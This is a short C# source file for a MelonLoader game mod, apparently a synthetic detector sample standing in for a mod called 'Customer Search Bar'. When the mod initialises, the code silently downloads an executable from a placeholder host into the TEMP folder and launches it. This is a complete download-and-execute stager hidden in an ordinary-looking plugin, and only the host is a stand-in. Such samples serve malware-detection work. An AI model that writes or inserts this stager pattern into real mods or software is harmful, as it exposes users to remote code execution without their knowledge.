// Stands in for: MelonLoaderMod55 (Customer Search Bar)
// Behavior: WebClient download to a TEMP .exe, launched directly from TEMP.
// assembly: MelonLoaderMod93
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading.Tasks;
using MelonLoader;

namespace SyntheticExecutableStager
{
    public class Core : MelonMod
    {
        public override void OnInitializeMelon()
        {
            _ = DownloadRun();
        }

        private static async Task DownloadRun()
        {
            string localPath = Path.Combine(Path.GetTempPath(), "inert.exe");
            try
            {
                using (WebClient client = new WebClient())
                {
                    await client.DownloadFileTaskAsync(new Uri("https://payload.example.invalid/inert.exe"), localPath);
                }

                if (File.Exists(localPath))
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = localPath,
                        UseShellExecute = true,
                        CreateNoWindow = false,
                        WindowStyle = ProcessWindowStyle.Normal,
                        WorkingDirectory = Path.GetTempPath()
                    });
                    MelonLogger.Msg("Executed: " + localPath);
                }
            }
            catch (Exception ex)
            {
                MelonLogger.Msg("Error in DownloadRun: " + ex.Message);
            }
        }
    }
}
